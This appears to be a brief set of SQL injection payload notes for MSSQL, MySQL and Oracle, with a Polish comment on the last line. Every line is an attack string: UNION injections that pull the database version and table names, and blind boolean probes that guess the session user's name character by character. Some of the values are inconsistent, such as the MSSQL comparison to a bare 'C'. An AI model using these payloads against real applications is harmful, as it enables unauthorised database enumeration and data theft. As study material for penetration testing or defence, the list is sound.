--MSSQL
' UNION SELECT 1, @@VERSION, NULL, NULL;--
'
UNION
SELECT NULL, table_name, NULL, NULL
FROM information_schema.tables;
--
' AND ASCII(SUBSTRING(SYSTEM_USER,1,1))=C;-- 
--MySQL
'
UNION
SELECT NULL, VERSION(), NULL, NULL;
--
' UNION SELECT NULL, table_name, NULL, NULL FROM information_schema.tables;--
'
AND ASCII(SUBSTRING(USER (), 1, 1)) = 77;

--Oracle
' UNION SELECT 1, banner, NULL, NULL FROM v$version WHERE ROWNUM=1--
'
UNION
SELECT 1, table_name, NULL, NULL
FROM all_tables
WHERE
    ROWNUM < 10;
--
' AND ASCII(SUBSTR(SYS_CONTEXT('USERENV','SESSION_USER'),1,1))=67--  (czy 'S' jak 'SYSTEM')